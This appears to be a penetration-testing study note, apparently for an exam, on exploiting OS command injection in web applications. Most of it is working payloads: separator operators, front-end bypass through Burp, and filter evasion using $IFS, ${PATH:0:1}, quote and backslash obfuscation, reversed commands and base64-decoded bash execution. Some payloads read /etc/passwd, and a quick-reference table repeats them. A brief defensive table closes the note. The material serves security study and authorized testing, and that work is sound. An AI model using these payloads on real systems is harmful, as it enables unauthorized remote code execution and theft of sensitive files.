# 09 — Command Injection
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ WEB_HUB]]

> [!TLDR]
> **WHEN:** Application passes user input to the underlying operating system shell (e.g., `ping`, `nslookup`, `traceroute`, file converters).
>
> **FLOW:** IDENTIFY INPUT → TEST OPERATORS (`;`, `|`, `%0a`) → BYPASS FRONT-END (Burp) → EVASION (Quotes/Env Vars/Base64) → RCE
>
> **PRIMARY CHECKS:** `;`, `|`, `&&`, `%0a`, `$IFS`, `${PATH:0:1}`, `bash<<<$(base64 -d<<<...)`
>
> **GOAL:** Execute arbitrary OS commands to achieve Remote Code Execution (RCE), read sensitive files, or spawn reverse shells with the privileges of the web server.

---

## 🎯 OBJECTIVE

Exploit improper input sanitization in applications that interact with the OS shell. By injecting shell metacharacters, manipulate the execution flow to break out of the intended command and run arbitrary payloads.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Discover hidden parameters that might trigger OS commands
ffuf -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt:FUZZ \
     -u "http://target.com/index.php?FUZZ=127.0.0.1" -mc 200 -fs <baseline_size>
```

## Manual

### Input Identification
Look for inputs that trigger backend OS-level actions:
- Network tools: `ping`, `traceroute`, `nslookup`, `dig`
- System info: `hostname`, `uptime`, `whoami`
- File operations: Image resizing (`convert`), PDF generation, antivirus scans

### Basic Operator Testing
```text
# Sequential execution
127.0.0.1; whoami
127.0.0.1 | whoami
127.0.0.1 && whoami
127.0.0.1 || whoami

# Newline (Universal)
127.0.0.1%0awhoami

# Background
127.0.0.1 & whoami
```

> [!CHECK]  
> **Look for:**
> - The injected command output (`www-data`, `root`) appearing alongside the original command output.
> - Instant error messages without network requests (indicates front-end validation).
> - Clean output (only the injected command shows) when using the Pipe (`|`) operator.

---

# 🧭 02 — DECISION TREE

```text
                     OS-LEVEL INPUT IDENTIFIED
                          │
                          ▼
                 Test Basic Operators (;, |, %0a)
                          │
                          ▼
                 Command Executed?
                    │           │
                   YES          NO (Blocked)
                    │           │
                    ▼           ▼
              Achieve RCE     Is it Front-End Validation?
              (whoami, id)    (Instant error, no HTTP request)
                    │           │
                   FAIL        YES          NO (Server-Side Filter)
                    │           │           │
                    ▼           ▼           ▼
              Check Filters  Burp Intercept  Identify Filter Type
              (WAF/Blacklist) & URL Encode    │
                    │           │           ▼
                    ▼           ▼      ┌─────┴──────┐
              Space blocked?  Bypassed  │            │
              (Use $IFS)                ▼            ▼
                    │           Command      Command Blacklist
                    ▼           Executed     (e.g., "whoami" blocked)
              Slash blocked?                  │
              (Use ${PATH:0:1})               ▼
                    │                  Obfuscate Command
                    ▼                  (Quotes, Case, Rev, Base64)
              RCE Achieved
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Basic Injection & Operators

> [!WHEN]  
> No filters are in place, or front-end validation is trivially bypassed.

### EXPLOIT
```text
# Semicolon (;) - Executes regardless of first command's success
ip=127.0.0.1; whoami

# Pipe (|) - Clean output (only shows injected command)
ip=127.0.0.1 | whoami

# Newline (%0a) - Universal separator, works on Linux & Windows
ip=127.0.0.1%0awhoami

# AND (&&) - Executes only if first command succeeds
ip=127.0.0.1 && whoami

# OR (||) - Executes only if first command fails
ip=invalid_ip || whoami
```

---

## Attack Vector 2 — Front-End Validation Bypass

> [!WHEN]  
> Browser shows an instant error (e.g., "Match the requested format") and no HTTP request is sent.

### EXPLOIT
1. Open **Burp Suite** and enable Intercept.
2. Submit a valid IP address (e.g., `127.0.0.1`).
3. Intercept the request and change the parameter:
   ```http
   ip=127.0.0.1%3b%20whoami
   ```
4. Forward the request. The server will execute the injected command.

> [!TIP]  
> **URL Encoding Reference:**
> `;` = `%3b` | `|` = `%7c` | `&` = `%26` | Space = `%20` | Newline = `%0a`

---

## Attack Vector 3 — Space & Path Character Bypass

> [!WHEN]  
> The application filters spaces (` `) or forward slashes (`/`), breaking standard commands like `ls /home`.

### EXPLOIT (Space Bypass)
```text
# Use Internal Field Separator ($IFS)
ip=127.0.0.1%0als${IFS}/home

# Use Tab character (%09)
ip=127.0.0.1%0als%09/home
```

### EXPLOIT (Slash Bypass)
```text
# Extract '/' from the PATH environment variable (Position 0, Length 1)
ip=127.0.0.1%0als${PATH:0:1}home

# Alternative variables for '/'
${HOME:0:1}
${PWD:0:1}
```

### EXPLOIT (Semicolon Bypass)
```text
# Extract ';' from LS_COLORS (Position 10)
ip=127.0.0.1${LS_COLORS:10:1}${IFS}whoami

# ASCII Shifting (Shift ':' to ';')
ip=127.0.0.1$(tr '!-}' '"-~'<<<:)${IFS}whoami
```

---

## Attack Vector 4 — Command Blacklist Bypass (Obfuscation)

> [!WHEN]  
> Specific commands (e.g., `cat`, `whoami`, `id`) are blacklisted by string matching.

### EXPLOIT (Quote Injection)
```text
# Single quotes (Linux & Windows)
ip=127.0.0.1%0aw'h'o'am'i

# Double quotes
ip=127.0.0.1%0aw"h"o"am"i
```

### EXPLOIT (Backslash Escaping - Linux)
```text
ip=127.0.0.1%0aw\ho\am\i
```

### EXPLOIT (Case Manipulation)
```text
# Windows (Case-insensitive)
ip=127.0.0.1%0aWHOAMI

# Linux (Requires translation)
ip=127.0.0.1%0a$(tr%09"[A-Z]"%09"[a-z]"<<<"WhOaMi")
```

### EXPLOIT (Reversed Commands)
```text
# Linux: Reverse "whoami" -> "imaohw"
ip=127.0.0.1%0a$(rev<<<'imaohw')

# Windows PowerShell:
iex "$('imaohw'[-1..-20] -join '')"
```

### EXPLOIT (Base64 Encoding - Ultimate Bypass)
```bash
# 1. Encode payload on attack machine
echo -n 'cat /etc/passwd | grep root' | base64
# Output: Y2F0IC9ldGMvcGFzc3dkIHwgZ3JlcCByb290

# 2. Inject decoding and execution command
ip=127.0.0.1%0abash<<<$(base64%09-d<<<Y2F0IC9ldGMvcGFzc3dkIHwgZ3JlcCByb290)
```

---

## Attack Vector 5 — Ultimate Payload Construction

> [!WHEN]  
> Multiple filters are active: Spaces blocked, Slashes blocked, Commands blacklisted.

### EXPLOIT
Combine all techniques into a single payload:
```text
# Target: cat /home/user/flag.txt
# Obfuscated: c'a't$IFS${PATH:0:1}home${PATH:0:1}user${PATH:0:1}flag.txt

ip=127.0.0.1%0ac'a't$IFS${PATH:0:1}home${PATH:0:1}user${PATH:0:1}flag.txt
```

---

# 🧪 04 — VERIFICATION

After exploitation:

```bash
# Verify execution context
ip=127.0.0.1%0awhoami
ip=127.0.0.1%0aid

# Verify system information
ip=127.0.0.1%0auname%09-a

# Read sensitive files
ip=127.0.0.1%0acat$IFS${PATH:0:1}etc${PATH:0:1}passwd
```

> [!SUCCESS]  
> The server returns the output of the injected commands, confirming RCE.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Command injection can easily disrupt services or leave artifacts.

### Action
- If you created files (e.g., `touch /tmp/shell.php`), delete them.
- If you spawned a reverse shell, terminate the listener and ensure no persistent cron jobs or backdoors were left behind (unless explicitly scoped for persistence testing).

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
COMMAND INJECTION
│
├── Identify OS-level input (ping, nslookup)
├── Test Operators (;, |, %0a, &&, ||)
│      └── Blocked by Front-End? → Burp Intercept & URL Encode
│
├── Filter Bypass Layer 1: Spaces & Paths
│      ├── Space → $IFS or %09
│      ├── Slash (/) → ${PATH:0:1}
│      └── Semicolon (;) → ${LS_COLORS:10:1} or tr shift
│
├── Filter Bypass Layer 2: Command Blacklists
│      ├── Quotes → w'h'o'am'i
│      ├── Backslashes → w\ho\am\i
│      ├── Case → WHOAMI or $(tr "[A-Z]" "[a-z]"<<<"WhOaMi")
│      ├── Reversed → $(rev<<<'imaohw')
│      └── Base64 → bash<<<$(base64 -d<<<<payload>)
│
└── Combine layers for ultimate bypass
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal | Payload / Command |
|---|---|
| Sequential Execution | `127.0.0.1; whoami` |
| Clean Output (Pipe) | `127.0.0.1 \| whoami` |
| Universal Newline | `127.0.0.1%0awhoami` |
| Space Bypass | `ls${IFS}/home` or `ls%09/home` |
| Slash (`/`) Bypass | `cat${PATH:0:1}etc${PATH:0:1}passwd` |
| Semicolon (`;`) Bypass | `echo${LS_COLORS:10:1}test` |
| Quote Obfuscation | `w'h'o'am'i` |
| Backslash Obfuscation | `w\ho\am\i` |
| Case Manipulation (Linux) | `$(tr "[A-Z]" "[a-z]"<<<"WhOaMi")` |
| Reversed Command | `$(rev<<<'imaohw')` |
| Base64 Execution | `bash<<<$(base64 -d<<<Y2F0IC9ldGMvcGFzc3dk)` |
| URL Encoded Semicolon | `%3b` |
| URL Encoded Pipe | `%7c` |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector | Detection | Mitigation |
|---|---|---|
| Basic Injection | WAF rules matching `;`, `|`, `&&` | **Never** pass user input directly to shell commands. Use language-specific APIs (e.g., `subprocess` in Python with `shell=False`). |
| Filter Bypass | Obfuscated payloads in logs | Implement strict **input allowlists** (e.g., regex for valid IP addresses only). |
| Front-End Bypass | N/A (Expected client behavior) | **Never** rely on client-side validation for security. |
| Base64/Rev Execution | Unusual process trees (`bash` spawning `base64`) | Deploy EDR to monitor anomalous process execution chains. |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **Command injection is a game of layers.** When the first operator (`;`) is blocked, you move to `%0a`. When spaces are blocked, you use `$IFS`. When slashes are blocked, you extract them from `${PATH}`. When the command itself is blacklisted, you obfuscate it with quotes or Base64. **Never stop at the first filter**; systematically layer bypass techniques until the shell executes.

> [!TLDR]  
> **1. Test Operators → 2. Bypass Front-End (Burp) → 3. Bypass Spaces/Paths ($IFS, ${PATH:0:1}) → 4. Obfuscate Commands (Quotes, Base64) → 5. Achieve RCE.**

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ WEB_HUB]]  ·  Manual home → [[README]]

> [!NOTE] 🔗 Related
> [[🔄 00_Shell_Workflow]]
